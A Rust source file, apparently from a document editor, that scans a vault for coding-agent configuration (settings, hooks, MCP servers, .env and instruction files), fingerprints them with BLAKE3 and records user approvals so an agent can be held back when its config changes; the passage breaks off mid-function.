//! The vault's own agent configuration: the files a coding agent reads from its working folder
//! when it starts (settings with hooks and helper commands, MCP servers, `.env` files,
//! instruction files), found and fingerprinted so the editor can ask before an agent starts
//! with them.
//!
//! - [`AGENT_CONFIG_PATHS`] is the list of those paths, by agent family. It is shared with
//!   anything else that must treat them specially ([`is_agent_config_path`],
//!   [`is_agent_instruction_path`]).
//! - [`scan_agent_config`] reads them (the only reader of hidden vault files besides plugin
//!   trust: plain `fs`, never through a [`crate::VaultStore`], which refuses hidden paths) into
//!   an [`AgentConfigSnapshot`] with a BLAKE3 fingerprint.
//! - [`ConfigApproval`]s (what the user trusted, by vault and family) live in the app config,
//!   outside the vault; [`ApprovedCopies`] keeps the approved texts beside the app's data, only
//!   to show what changed.
//!
//! Not covered: the user's global agent config (`~/.claude`, `~/.gemini`), folders above the
//! vault, `.git/hooks`, and instruction files in subfolders.

use std::collections::{BTreeMap, HashMap};
use std::fs;
use std::io::Read;
use std::path::{Path, PathBuf};

use directories::ProjectDirs;
use serde::{Deserialize, Serialize};

use crate::config::AppConfig;

/// Most bytes of one file kept for display (the whole file is always hashed).
pub const MAX_DISPLAY_BYTES: usize = 64 * 1024;
/// A config folder with more files than this can't be pinned (asked each time).
pub const MAX_FOLDER_FILES: usize = 500;
/// A config folder (or file) larger than this in all can't be pinned.
pub const MAX_FOLDER_BYTES: u64 = 32 * 1024 * 1024;
/// A config folder with more entries (files and folders) than this can't be pinned.
pub const MAX_FOLDER_ENTRIES: usize = 2000;
/// A config folder nested deeper than this can't be pinned.
pub const MAX_FOLDER_DEPTH: usize = 16;
/// Most bytes of a settings, MCP or `.env` file kept as text, to read what it runs.
pub const MAX_PARSE_BYTES: usize = 4 * 1024 * 1024;
/// Most bytes of one file kept in [`ApprovedCopies`].
const MAX_COPY_BYTES: usize = 64 * 1024;
/// Most bytes of all the files of one approval kept in [`ApprovedCopies`].
const MAX_COPIES_BYTES: usize = 256 * 1024;
/// Tag mixed into every fingerprint: a new scheme never matches an old approval.
const FINGERPRINT_TAG: &[u8] = b"doc-editor agent-config v2\0";

/// Which agent reads a config path. [`AgentFamily::Other`] (any other ACP agent) is checked
/// against every path, since what it reads isn't known.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, PartialOrd, Ord)]
pub enum AgentFamily {
    Claude,
    Gemini,
    Antigravity,
    Other,
}

impl AgentFamily {
    pub const ALL: [AgentFamily; 4] = [
        AgentFamily::Claude,
        AgentFamily::Gemini,
        AgentFamily::Antigravity,
        AgentFamily::Other,
    ];

    /// The family's key in stored approvals.
    pub fn id(self) -> &'static str {
        match self {
            AgentFamily::Claude => "claude",
            AgentFamily::Gemini => "gemini",
            AgentFamily::Antigravity => "antigravity",
            AgentFamily::Other => "other",
        }
    }

    pub fn from_id(id: &str) -> Option<Self> {
        Self::ALL.into_iter().find(|f| f.id() == id)
    }

    /// The agent's name in sentences ("settings for Claude Code").
    pub fn name(self) -> &'static str {
        match self {
            AgentFamily::Claude => "Claude Code",
            AgentFamily::Gemini => "Gemini CLI",
            AgentFamily::Antigravity => "Antigravity",
            AgentFamily::Other => "this agent",
        }
    }

    /// The family of the program that starts an agent, by its file name without folder or
    /// extension, ignoring case: `claude-agent-acp` (or the older `claude-code-acp`) is
    /// Claude Code's adapter, `gemini` Gemini CLI, `agy` Antigravity; anything else is Other.
    pub fn from_program(program: &str) -> Self {
        match program_stem(program).as_str() {
            "claude-agent-acp" | "claude-code-acp" => AgentFamily::Claude,
            "gemini" => AgentFamily::Gemini,
            "agy" => AgentFamily::Antigravity,
            _ => AgentFamily::Other,
        }
    }
}

/// `program`'s file name, lowercased, without a Windows launcher extension.
fn program_stem(program: &str) -> String {
    let name = program
        .rsplit(['/', '\\'])
        .next()
        .unwrap_or(program)
        .to_lowercase();
    for ext in [".exe", ".cmd", ".bat", ".ps1"] {
        if let Some(stem) = name.strip_suffix(ext) {
            return stem.to_owned();
        }
    }
    name
}

/// What a config file can do when the agent starts with it.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, PartialOrd, Ord)]
pub enum ConfigClass {
    /// Settings, which may name commands to run (hooks, helpers).
    Settings,
    /// MCP servers the agent starts.
    Mcp,
    /// Environment variables for the agent.
    Env,
    /// Hook scripts.
    Hooks,
    /// Extensions, skills, subagents and commands.
    Extensions,
    /// Instructions the agent follows (`CLAUDE.md`, `AGENTS.md`, `GEMINI.md`).
    Instructions,
}

/// One known agent-config path, relative to the vault root.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct ConfigPath {
    /// Slash path, as the agent names it.
    pub rel: &'static str,
    /// A folder: every file under it counts.
    pub dir: bool,
    pub class: ConfigClass,
    /// The agents that read it (and [`AgentFamily::Other`], which is checked against all).
    pub families: &'static [AgentFamily],
}

use AgentFamily::{Antigravity as AG, Claude as CL, Gemini as GE};
use ConfigClass::*;

const fn file(
    rel: &'static str,
    class: ConfigClass,
    families: &'static [AgentFamily],
) -> ConfigPath {
    ConfigPath {
        rel,
        dir: false,
        class,
        families,
    }
}

const fn dir(
    rel: &'static str,
    class: ConfigClass,
    families: &'static [AgentFamily],
) -> ConfigPath {
    ConfigPath {
        rel,
        dir: true,
        class,
        families,
    }
}

/// The agent-config paths a vault can hold, for every family.
pub const AGENT_CONFIG_PATHS: &[ConfigPath] = &[
    // Claude Code.
    file(".claude/settings.json", Settings, &[CL]),
    file(".claude/settings.local.json", Settings, &[CL]),
    dir(".claude/hooks", Hooks, &[CL]),
    dir(".claude/skills", Extensions, &[CL]),
    dir(".claude/agents", Extensions, &[CL]),
    dir(".claude/commands", Extensions, &[CL]),
    dir(".claude/workflows", Extensions, &[CL]),
    dir(".claude/routines", Extensions, &[CL]),
    dir(".claude/output-styles", Extensions, &[CL]),
    dir(".claude/agent-memory", Instructions, &[CL]),
    dir(".claude/rules", Instructions, &[CL]),
    file(".mcp.json", Mcp, &[CL]),
    file("CLAUDE.md", Instructions, &[CL]),
    file("CLAUDE.local.md", Instructions, &[CL]),
    file(".claude/CLAUDE.md", Instructions, &[CL]),
    // Gemini CLI.
    file(".gemini/settings.json", Settings, &[GE]),
    dir(".gemini/extensions", Extensions, &[GE]),
    dir(".gemini/commands", Extensions, &[GE]),
    dir(".gemini/skills", Extensions, &[GE]),
    dir(".gemini/agents", Extensions, &[GE]),
    dir(".gemini/policies", Settings, &[GE]),
    file(".gemini/.env", Env, &[GE]),
    file(".env", Env, &[GE]),
    file("GEMINI.md", Instructions, &[GE, AG]),
    // Antigravity (and other agents that follow the shared conventions); `.agents/skills`
    // is Gemini CLI's too.
    dir(".agents", Extensions, &[AG, GE]),
    dir(".agent", Extensions, &[AG]),
    file("AGENTS.md", Instructions, &[AG]),
    // Other agents (and Antigravity, whose list isn't known for sure).
    dir(".codex", Settings, &[]),
    file("opencode.json", Settings, &[]),
    file("opencode.jsonc", Settings, &[]),
    dir(".opencode", Settings, &[]),
    dir(".qwen", Settings, &[]),
    dir(".cursor", Settings, &[]),
    file(".vscode/mcp.json", Mcp, &[]),
    dir(".kiro", Settings, &[]),
    file(".zed/settings.json", Settings, &[]),
    file("AGENT.md", Instructions, &[]),
];

impl ConfigPath {
    /// Whether `family` reads this path. Antigravity is checked against every path, as other
    /// agents are, until what it reads is known for sure.
    pub fn read_by(&self, family: AgentFamily) -> bool {
        matches!(family, AgentFamily::Other | AgentFamily::Antigravity)
            || self.families.contains(&family)
    }
}

/// The paths `family` reads.
pub fn agent_config_paths(family: AgentFamily) -> impl Iterator<Item = &'static ConfigPath> {
    AGENT_CONFIG_PATHS.iter().filter(move |p| p.read_by(family))
}

/// `rel`'s components: `\` taken as `/`, empty and `.` parts dropped, lowercased.
fn components(rel: &str) -> Vec<String> {
    rel.split(['/', '\\'])
        .filter(|c| !c.is_empty() && *c != ".")
        .map(str::to_lowercase)
        .collect()
}

/// The known config path `rel` (a vault-relative path, `/` or `\` separated) is, or is
/// inside, whatever the case.
pub fn config_path_of(rel: &str) -> Option<&'static ConfigPath> {
    let parts = components(rel);
    if parts.is_empty() {
        return None;
    }
    AGENT_CONFIG_PATHS.iter().find(|p| {
        let own = components(p.rel);
        if p.dir {
            parts.len() >= own.len() && parts[..own.len()] == own[..]
        } else {
            parts == own
        }
    })
}

/// Whether `rel` is one of the [`AGENT_CONFIG_PATHS`] (or inside one of its folders), for any
/// agent. Case is ignored, and `\` counts as `/`.
pub fn is_agent_config_path(rel: &str) -> bool {
    config_path_of(rel).is_some()
}

/// The names of the files agents take instructions from in any folder (besides a skill's
/// `SKILL.md`, see [`is_agent_instruction_path`]).
pub const AGENT_INSTRUCTION_NAMES: [&str; 6] = [
    "AGENTS.md",
    "AGENT.md",
    "CLAUDE.md",
    "CLAUDE.local.md",
    "GEMINI.md",
    "SKILL.md",
];

/// Whether `rel` is an agent instruction file in any folder: `AGENTS.md`, `AGENT.md`,
/// `CLAUDE.md`, `CLAUDE.local.md` or `GEMINI.md`, a skill's `SKILL.md` anywhere under a
/// `skills` folder, or any other file of a skill (`skills/<name>/…`, at any depth: the scripts
/// and references a skill points to run or are read when it fires). `\` counts as `/`, and
/// names are compared loosely, so that no spelling a disk could take for the same file slips
/// by: case is ignored (with `ſ` taken as `s`, and the Kelvin sign as `k`), and trailing dots
/// and spaces, which Windows drops, are too.
///
/// Files that `CLAUDE.md` or `GEMINI.md` import with an `@path` line aren't covered.
pub fn is_agent_instruction_path(rel: &str) -> bool {
    let parts: Vec<String> = rel
        .split(['/', '\\'])
        .filter(|c| !c.is_empty() && *c != ".")
        .map(fold_name)
        .collect();
    let Some((name, folders)) = parts.split_last() else {
        return false;
    };
    let is = |known: &str| *name == fold_name(known);
    if is("SKILL.md") {
        return folders.iter().any(|f| *f == "skills");
    }
    // A file in a skill's own folder: a `skills` folder with at least one folder below it.
    let in_skill = folders.iter().rev().skip(1).any(|f| *f == "skills");
    in_skill || AGENT_INSTRUCTION_NAMES.iter().any(|known| is(known))
}

/// Whether a file or folder `name` is a `skills` folder's, compared as loosely as
/// [`is_agent_instruction_path`] compares names.
pub fn is_skills_folder_name(name: &str) -> bool {
    fold_name(name) == "skills"
}

/// Whether a change to `rel` can steer agents: an instruction file
/// ([`is_agent_instruction_path`]) or a file that configures them ([`is_agent_config_path`],
/// such as `opencode.json`, which can add an MCP server that runs code at the next start).
pub fn steers_agents(rel: &str) -> bool {
    is_agent_instruction_path(rel) || is_agent_config_path(rel)
}

/// The files, by vault-relative pattern, a change to which always waits for the user, in
/// plain words, as `doc` lists them: the instruction files ([`AGENT_INSTRUCTION_NAMES`],
/// in any folder), a skill's folder, and the agent config files that aren't hidden (hidden
/// ones can't be written through the editor at all).
pub fn protected_agent_patterns() -> Vec<String> {
    let mut out: Vec<String> = AGENT_INSTRUCTION_NAMES
        .iter()
        .filter(|n| **n != "SKILL.md")
        .map(|n| (*n).to_owned())
        .collect();
    out.push("skills/<name>/…".to_owned());
    out.extend(
        AGENT_CONFIG_PATHS
            .iter()
            .filter(|p| !p.rel.starts_with('.') && p.class != ConfigClass::Instructions)
            .map(|p| p.rel.to_owned()),
    );
    out
}

/// A file or folder name as a case-insensitive disk might take it: lowercased (the Kelvin
/// sign becomes `k`), `ſ` as `s`, without the trailing dots and spaces Windows ignores.
fn fold_name(name: &str) -> String {
    name.trim_end_matches(['.', ' '])
        .to_lowercase()
        .replace('ſ', "s")
}

/// How a config file was read.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum FileState {
    /// Read and hashed; its text is kept (cut at [`MAX_PARSE_BYTES`]).
    Read,
    /// Read and hashed, but not text (it has NUL bytes).
    Binary,
    /// Couldn't be read: hashed as a constant marker.
    Unreadable,
    /// Can't be pinned (a folder link inside a config folder, or too many or too large
    /// files): it is never trusted, and asked about at each start.
    Unpinnable,
}

impl FileState {
    fn tag(self) -> u8 {
        match self {
            FileState::Read => b'r',
            FileState::Binary => b'b',
            FileState::Unreadable => b'u',
            FileState::Unpinnable => b'p',
        }
    }
}

/// Where a config file reached through a symlink really is.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ConfigLink {
    pub target: PathBuf,
    /// The target is outside the vault (its content can change without the vault changing).
    pub outside_vault: bool,
}

/// One config file found in the vault.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ConfigFile {
    /// Slash path from the vault root, as found on disk.
    pub rel: String,
    pub class: ConfigClass,
    pub state: FileState,
    /// BLAKE3 of the whole file, hex (a marker when it couldn't be read or pinned).
    pub hash: String,
    /// Its text (lossy UTF-8) when [`FileState::Read`], up to [`MAX_PARSE_BYTES`]; none for a
    /// file reached through a link out of the vault.
    pub text: Option<String>,
    /// Its size in bytes (for a folder that can't be pinned: the bytes seen before giving up).
    pub len: u64,
    /// The text is only the file's start.
    pub cut: bool,
    pub link: Option<ConfigLink>,
    /// Why it can't be pinned (or read), in plain words.
    pub unpinnable_reason: Option<String>,
}

/// The vault's agent config for one family, as found now.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct AgentConfigSnapshot {
    pub family: AgentFamily,
    /// Sorted by `rel`.
    pub files: Vec<ConfigFile>,
    /// BLAKE3 over every file's path, state, size and hash; `None` when there are no files.
    pub fingerprint: Option<String>,
    /// No file is [`FileState::Unpinnable`]: the snapshot can be trusted.
    pub pinnable: bool,
}

impl AgentConfigSnapshot {
    fn new(family: AgentFamily, mut files: Vec<ConfigFile>) -> Self {
        files.sort_by(|a, b| a.rel.cmp(&b.rel));
        files.dedup_by(|a, b| a.rel == b.rel);
        let fingerprint = fingerprint(&files);
        let pinnable = files.iter().all(|f| f.state != FileState::Unpinnable);
        Self {
            family,
            files,
            fingerprint,
            pinnable,
        }
    }

    /// Each file's hash, by path.
    pub fn file_hashes(&self) -> BTreeMap<String, String> {
        self.files
            .iter()
            .map(|f| (f.rel.clone(), f.hash.clone()))
            .collect()
    }

    pub fn file(&self, rel: &str) -> Option<&ConfigFile> {
        self.files.iter().find(|f| f.rel == rel)
    }

    /// A snapshot of the given texts, as if read from a vault (for scenes and tests).
    pub fn from_texts(family: AgentFamily, texts: &[(&str, &str)]) -> Self {
        let files = texts
            .iter()
            .map(|(rel, text)| ConfigFile {
                rel: (*rel).to_owned(),
                class: config_path_of(rel).map_or(ConfigClass::Settings, |p| p.class),
                state: FileState::Read,
                hash: blake3::hash(text.as_bytes()).to_hex().to_string(),
                text: Some((*text).to_owned()),
                len: text.len() as u64,
                cut: false,
                link: None,
                unpinnable_reason: None,
            })
            .collect();
        Self::new(family, files)
    }
}

fn fingerprint(files: &[ConfigFile]) -> Option<String> {
    if files.is_empty() {
        return None;
    }
    let mut h = blake3::Hasher::new();
    h.update(FINGERPRINT_TAG);
    for f in files {
        h.update(f.rel.as_bytes());
        h.update(&[0, f.state.tag()]);
        h.update(&f.len.to_le_bytes());
        h.update(f.hash.as_bytes());
        h.update(&[0]);
    }
    Some(h.finalize().to_hex().to_string())
}

/// The marker hash of a file that couldn't be read.
const UNREADABLE: &str = "unreadable";
/// The marker hash of a file or folder that can't be pinned.
const UNPINNABLE: &str = "unpinnable";

/// Read the agent config `family` would load from the vault at `vault_root`: the
/// [`AGENT_CONFIG_PATHS`] there, and those it reads from folders above the vault (see
/// [`parent_config_paths`]).
pub fn scan_agent_config(vault_root: &Path, family: AgentFamily) -> AgentConfigSnapshot {
    scan_agent_config_with(vault_root, family, &[])
}

/// [`scan_agent_config`], with `extra` vault files or folders pinned too (by slash path from
/// the vault root, and their class): the scripts and folders the config's commands name. One
/// that climbs out of the vault (`..`, an absolute path) is left out.
///
/// Each path is joined to the root a component at a time; a file reached through a symlink
/// (itself or a folder on the way) is hashed by what it points to and says where that is; one
/// that leads out of the vault keeps no text (it is hashed, never shown). Anything that isn't
/// a plain file or folder (a FIFO, a device) is never opened. A config folder is walked
/// without following links inside it: a folder link there, a name that isn't valid text, more
/// than [`MAX_FOLDER_FILES`] files, [`MAX_FOLDER_ENTRIES`] entries, [`MAX_FOLDER_DEPTH`]
/// levels or [`MAX_FOLDER_BYTES`] make it one entry that can't be pinned.
pub fn scan_agent_config_with(
    vault_root: &Path,
    family: AgentFamily,
    extra: &[(String, ConfigClass)],
) -> AgentConfigSnapshot {
    let canonical_root = fs::canonicalize(vault_root).unwrap_or_else(|_| vault_root.to_owned());
    let mut files = Vec::new();
    let join = |rel: &str| {
        let mut abs = vault_root.to_path_buf();
        for part in rel.split('/') {
            abs.push(part);
        }
        abs
    };
    for path in agent_config_paths(family) {
        scan_entry(
            &join(path.rel),
            path.rel,
            path.class,
            &canonical_root,
            &mut files,
        );
    }
    for (rel, abs, class) in parent_config_paths(vault_root, family) {
        scan_entry(&abs, &rel, class, &canonical_root, &mut files);
    }
    for (rel, class) in extra {
        let parts: Vec<&str> = rel
            .split('/')
            .filter(|p| !p.is_empty() && *p != ".")
            .collect();
        if parts.is_empty() || parts.contains(&"..") || Path::new(rel).is_absolute() {
            continue;
        }
        let rel = parts.join("/");
        if files
            .iter()
            .any(|f: &ConfigFile| f.rel == rel || rel.starts_with(f.rel.as_str()))
        {
            continue;
        }
        scan_entry(&join(&rel), &rel, *class, &canonical_root, &mut files);
    }
    AgentConfigSnapshot::new(family, files)
}

/// Most folders above the vault looked at.
const MAX_PARENT_LEVELS: usize = 12;

/// The config files `family` reads from folders above the vault, as (`../`-relative slash
/// path, absolute path, class), nearest first: for Gemini CLI, the first `.gemini/.env` or
/// `.env` above a vault that has neither (as Gemini looks for one); for Claude Code, each
/// folder's `CLAUDE.md` and `CLAUDE.local.md`, and up to the git repository's root around the
/// vault, its `.claude/agents`, `.claude/skills` and `.claude/commands`. The search stops below
/// the user's home folder (whose files are the user's own) and the disk's root.
pub fn parent_config_paths(
    vault_root: &Path,
    family: AgentFamily,
) -> Vec<(String, PathBuf, ConfigClass)> {
    let home = crate::user_home_dir();
    let stop = |dir: &Path| dir.parent().is_none() || home.as_deref() == Some(dir);
    let mut ancestors = Vec::new();
    let mut up = String::new();
    for dir in vault_root.ancestors().skip(1).take(MAX_PARENT_LEVELS) {
        if stop(dir) {
            break;
        }
        up.push_str("../");
        ancestors.push((up.clone(), dir.to_path_buf()));
    }
    let mut out = Vec::new();
    let reads = |rel: &str| agent_config_paths(family).any(|p| p.rel == rel);
    if reads(".env")
        && !vault_root.join(".env").exists()
        && !vault_root.join(".gemini/.env").exists()
    {
        if let Some((up, dir, name)) = ancestors.iter().find_map(|(up, dir)| {
            [".gemini/.env", ".env"]
                .into_iter()
                .find(|n| dir.join(n).exists())
                .map(|n| (up, dir, n))
        }) {
            out.push((format!("{up}{name}"), dir.join(name), ConfigClass::Env));
        }
    }
    if reads("CLAUDE.md") {
        // The repository around the vault (none if the vault is its root, or isn't in one).
        let git_root = (!vault_root.join(".git").exists())
            .then(|| ancestors.iter().position(|(_, d)| d.join(".git").exists()))
            .flatten();
        for (i, (up, dir)) in ancestors.iter().enumerate() {
            for name in ["CLAUDE.md", "CLAUDE.local.md"] {
                out.push((
                    format!("{up}{name}"),
                    dir.join(name),
                    ConfigClass::Instructions,
                ));
            }
            if git_root.is_some_and(|g| i <= g) {
                for name in [".claude/agents", ".claude/skills", ".claude/commands"] {
                    out.push((
                        format!("{up}{name}"),
                        dir.join(name),
                        ConfigClass::Extensions,
                    ));
                }
            }
        }
    }
    out
}

/// What is at `abs` (`rel`): a file, a folder walked, or something that can't be read.
fn scan_entry(
    abs: &Path,
    rel: &str,
    class: ConfigClass,
    canonical_root: &Path,
    out: &mut Vec<ConfigFile>,
) {
    if fs::symlink_metadata(abs).is_err() {
        return;
    }
    match fs::metadata(abs) {
        // A link to nothing: still worth naming.
        Err(_) => out.push(unreadable(rel.to_owned(), class, abs, canonical_root, None)),
        Ok(meta) if meta.is_dir() => scan_folder(abs, rel, class, canonical_root, out),
        Ok(meta) if meta.is_file() => {
            out.push(read_file(rel.to_owned(), class, abs, canonical_root))
        }
        Ok(_) => out.push(unreadable(
            rel.to_owned(),
            class,
            abs,
            canonical_root,
            Some("it isn't a plain file"),
        )),
    }
}

/// Where `abs` really is, when a symlink is on the way to it. `rel` may start with `../`
/// (a folder above the vault): then it is never "outside the vault" for being there.
fn link_of(abs: &Path, canonical_root: &Path, rel: &str) -> Option<ConfigLink> {
    let target = fs::canonicalize(abs).ok()?;
    let mut expected = canonical_root.to_path_buf();
    for part in rel.split('/') {
        if part == ".." {
            expected.pop();
        } else {
            expected.push(part);
        }
    }
    // Compared without case: on a case-insensitive disk the names may differ in case only.
    let same = target.to_string_lossy().to_lowercase() == expected.to_string_lossy().to_lowercase();
    (!same).then(|| ConfigLink {
        outside_vault: !target.starts_with(canonical_root),
        target,
    })
}

fn unreadable(
    rel: String,
    class: ConfigClass,
    abs: &Path,
    canonical_root: &Path,
    why: Option<&str>,
) -> ConfigFile {
    let link = fs::read_link(abs).ok().map(|target| ConfigLink {
        outside_vault: !target.starts_with(canonical_root),
        target,
    });
    ConfigFile {
        rel,
        class,
        state: FileState::Unreadable,
        hash: match why {
            Some(w) => format!("{UNREADABLE}: {w}"),
            None => UNREADABLE.to_owned(),
        },
        text: None,
        len: 0,
        cut: false,
        link,
        unpinnable_reason: why.map(str::to_owned),
    }
}

/// How much of a file is kept as text: all of it up to [`MAX_PARSE_BYTES`], so what it runs
/// (a hook, a skill's `!` line, an import) can be read from all of it; what is drawn of it is
/// cut later, for display only.
fn kept_bytes(_class: ConfigClass) -> usize {
    MAX_PARSE_BYTES
}

/// Open `abs` for reading without blocking on a FIFO swapped in since it was looked at.
fn open_plain(abs: &Path) -> std::io::Result<fs::File> {
    let mut opts = fs::OpenOptions::new();
    opts.read(true);
    #[cfg(unix)]
    {
        use std::os::unix::fs::OpenOptionsExt;
        opts.custom_flags(libc::O_NONBLOCK);
    }
    let f = opts.open(abs)?;
    if !f.metadata()?.is_file() {
        return Err(std::io::Error::other("not a plain file"));
    }
    Ok(f)
}

/// Hash all of `abs` and keep its start as text (none for a file outside the vault).
fn read_file(rel: String, class: ConfigClass, abs: &Path, canonical_root: &Path) -> ConfigFile {
    let link = link_of(abs, canonical_root, &rel);
    let outside = link.as_ref().is_some_and(|l| l.outside_vault);
    let Ok(mut f) = open_plain(abs) else {
        let mut file = unreadable(rel, class, abs, canonical_root, None);
        file.link = link;
        return file;
    };
    let keep = kept_bytes(class);
    let mut hasher = blake3::Hasher::new();
    let mut start = Vec::new();
    let mut len = 0u64;
    let mut buf = vec![0u8; 64 * 1024];
    loop {
        match f.read(&mut buf) {
            Ok(0) => break,
            Ok(n) => {
                hasher.update(&buf[..n]);
                if start.len() < keep {
                    let room = keep - start.len();
                    start.extend_from_slice(&buf[..n.min(room)]);
                }
                len += n as u64;
                if len > MAX_FOLDER_BYTES {
                    return ConfigFile {
                        rel,
                        class,
                        state: FileState::Unpinnable,
                        hash: UNPINNABLE.to_owned(),
                        text: None,
                        len,
                        cut: true,
                        link,
                        unpinnable_reason: Some("it is larger than 32 MB".to_owned()),
                    };
                }
            }
            Err(e) if e.kind() == std::io::ErrorKind::Interrupted => {}
            Err(_) => {
                let mut file = unreadable(rel, class, abs, canonical_root, None);
                file.link = link;
                return file;
            }
        }
    }
    let binary = start.contains(&0);
    ConfigFile {
        rel,
        class,
        state: if binary {
            FileState::Binary
        } else {
            FileState::Read
        },
        hash: hasher.finalize().to_hex().to_string(),
        // What a link out of the vault points to is never shown (it may be any file).
        text: (!binary && !outside).then(|| String::from_utf8_lossy(&start).into_owned()),
        len,
        cut: len > keep as u64,
        link,
        unpinnable_reason: None,
    }
}

/// Every file under the config folder `abs` (`rel`), or one unpinnable entry for the folder.
fn scan_folder(
    abs: &Path,
    rel: &str,
    class: ConfigClass,
    canonical_root: &Path,
    out: &mut Vec<ConfigFile>,
) {
    let unpinnable = |reason: &str, len: u64| ConfigFile {
        rel: format!("{rel}/"),
        class,
        state: FileState::Unpinnable,
        hash: UNPINNABLE.to_owned(),
        text: None,
        len,
        cut: false,
        link: link_of(abs, canonical_root, rel),
        unpinnable_reason: Some(reason.to_owned()),
    };
    let mut found = Vec::new();
    let mut total = 0u64;
    for (entries, entry) in walkdir::WalkDir::new(abs)
        .follow_links(false)
        .max_depth(MAX_FOLDER_DEPTH + 1)
        .sort_by_file_name()
        .into_iter()
        .enumerate()
    {
        let Ok(entry) = entry else {
            out.push(unpinnable("a part of it couldn't be read", total));
            return;
        };
        if entries > MAX_FOLDER_ENTRIES {
            out.push(unpinnable(
                "it holds more than 2000 files and folders",
                total,
            ));
            return;
        }
        if entry.depth() > MAX_FOLDER_DEPTH {
            out.push(unpinnable("its folders are nested too deep", total));
            return;
        }
        if entry.depth() > 0 && entry.path_is_symlink() && entry.path().is_dir() {
            out.push(unpinnable("it holds a link to a folder", total));
            return;
        }
        if entry.depth() == 0 || entry.file_type().is_dir() {
            continue;
        }
        let Ok(inner) = entry.path().strip_prefix(abs) else {
            continue;
        };
        if inner.to_str().is_none() {
            out.push(unpinnable("a file name in it isn't valid text", total));
            return;
        }
        found.push((
            format!("{rel}/{}", crate::normalize_slash_path(inner)),
            entry.path().to_path_buf(),
        ));
        total += fs::metadata(entry.path()).map_or(0, |m| m.len());
        if found.len() > MAX_FOLDER_FILES {
            out.push(unpinnable("it holds more than 500 files", total));
            return;
        }
        if total > MAX_FOLDER_BYTES {
            out.push(unpinnable("it holds more than 32 MB", total));
            return;
        }
    }
    for (file_rel, file_abs) in found {
        scan_entry(&file_abs, &file_rel, class, canonical_root, out);
    }
}

/// What the user trusted for one vault and family.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ConfigApproval {
    /// The [`AgentConfigSnapshot::fingerprint`] trusted.
    pub fingerprint: String,
    /// Each trusted file's hash, by path (to say which files changed since).
    #[serde(default)]
    pub files: BTreeMap<String, String>,
    /// When, in milliseconds since 1970.
    #[serde(default)]
    pub approved_at: i64,
}

impl ConfigApproval {
    /// An approval of `snapshot` now; `None` when it has no fingerprint.
    pub fn of(snapshot: &AgentConfigSnapshot) -> Option<Self> {
        let now = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map_or(0, |d| d.as_millis() as i64);
        Some(Self {
            fingerprint: snapshot.fingerprint.clone()?,
            files: snapshot.file_hashes(),
            approved_at: now,
        })
    }
}

/// Approvals by vault key, then family id.
pub type ConfigApprovals = HashMap<String, HashMap<String, ConfigApproval>>;

/// [`AppConfig::agent_config_trust`], read leniently: an entry that can't be read is dropped
/// (so that vault's agent asks again), never an error for the whole config.
pub(crate) fn lenient_approvals<'de, D>(d: D) -> std::result::Result<ConfigApprovals, D::Error>
where
    D: serde::Deserializer<'de>,
{
    let raw = serde_json::Value::deserialize(d)?;
    let serde_json::Value::Object(vaults) = raw else {
        return Ok(HashMap::new());
    };
    Ok(vaults
        .into_iter()
        .filter_map(|(vault, families)| {
            let serde_json::Value::Object(families) = families else {
                return None;
            };
            let families: HashMap<String, ConfigApproval> = families
                .into_iter()
                .filter(|(id, _)| AgentFamily::from_id(id).is_some())
                .filter_map(|(id, v)| {
                    serde_json::from_value::<ConfigApproval>(v)
                        .ok()
                        .filter(|a| !a.fingerprint.is_empty())
                        .map(|a| (id, a))
                })
                .collect();
            (!families.is_empty()).then_some((vault, families))
        })
        .collect())
}

impl AppConfig {
    /// What the user trusted of the vault at `vault_root`'s config for `family`.
    pub fn agent_config_approval(
        &self,
        vault_root: &Path,
        family: AgentFamily,
    ) -> Option<&ConfigApproval> {
        let key = vault_root.to_string_lossy();
        self.agent_config_trust.get(key.as_ref())?.get(family.id())
    }

    pub fn set_agent_config_approval(
        &mut self,
        vault_root: &Path,
        family: AgentFamily,
        approval: ConfigApproval,
    ) {
        let key = vault_root.to_string_lossy().to_string();
        self.agent_config_trust
            .entry(key)
            .or_default()
            .insert(family.id().to_owned(), approval);
    }

    /// Forget every approval of the vault's agent config (its agents ask again).
    pub fn forget_agent_config_approvals(&mut self, vault_root: &Path) {
        let key = vault_root.to_string_lossy();
        self.agent_config_trust.remove(key.as_ref());
    }
}

/// One approved file's text, kept to show what changed in it.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ApprovedCopy {
    pub hash: String,
    pub text: String,
}

#[derive(Debug, Default, Serialize, Deserialize)]
struct CopiesFile {
    #[serde(default)]
    files: BTreeMap<String, ApprovedCopy>,
}

/// The approved texts of a vault's config files, in the app's data folder (never the vault):
/// only for showing what changed. Trust never depends on them; a copy whose hash isn't the
/// approved one is ignored.
#[derive(Debug, Clone, Default)]
pub struct ApprovedCopies {
    dir: Option<PathBuf>,
}

impl ApprovedCopies {
    /// Copies kept in `dir`; `None` keeps none.
    pub fn new(dir: Option<PathBuf>) -> Self {
        Self { dir }
    }

    /// `agent-config` in the app's local data folder.
    pub fn default_dir() -> Option<PathBuf> {
        ProjectDirs::from("com", "doceditor", "DocEditor")
            .map(|dirs| dirs.data_local_dir().join("agent-config"))
    }

    fn path(&self, vault_root: &Path, family: AgentFamily) -> Option<PathBuf> {
        let dir = self.dir.as_ref()?;
        let key = vault_root.to_string_lossy();
        let hash = blake3::hash(key.as_bytes()).to_hex();
        let stem: String = vault_root
            .file_name()
            .map(|n| n.to_string_lossy().into_owned())
            .unwrap_or_default()
            .chars()
            .take(32)
            .map(|c| {
                if c.is_ascii_alphanumeric() || c == '-' || c == '_' {
                    c.to_ascii_lowercase()
                } else {
                    '-'
                }
            })
            .collect();
        Some(dir.join(format!("{stem}-{}-{}.json", &hash[..16], family.id())))
    }

    /// The kept texts, by path, each only if its hash is `approved`'s for that path.
    pub fn load(
        &self,
        vault_root: &Path,
        family: AgentFamily,
        approved: &BTreeMap<String, String>,
    ) -> BTreeMap<String, String> {
        let Some(path) = self.path(vault_root, family) else {
            return BTreeMap::new();
        };
        let Ok(raw) = fs::read_to_string(path) else {
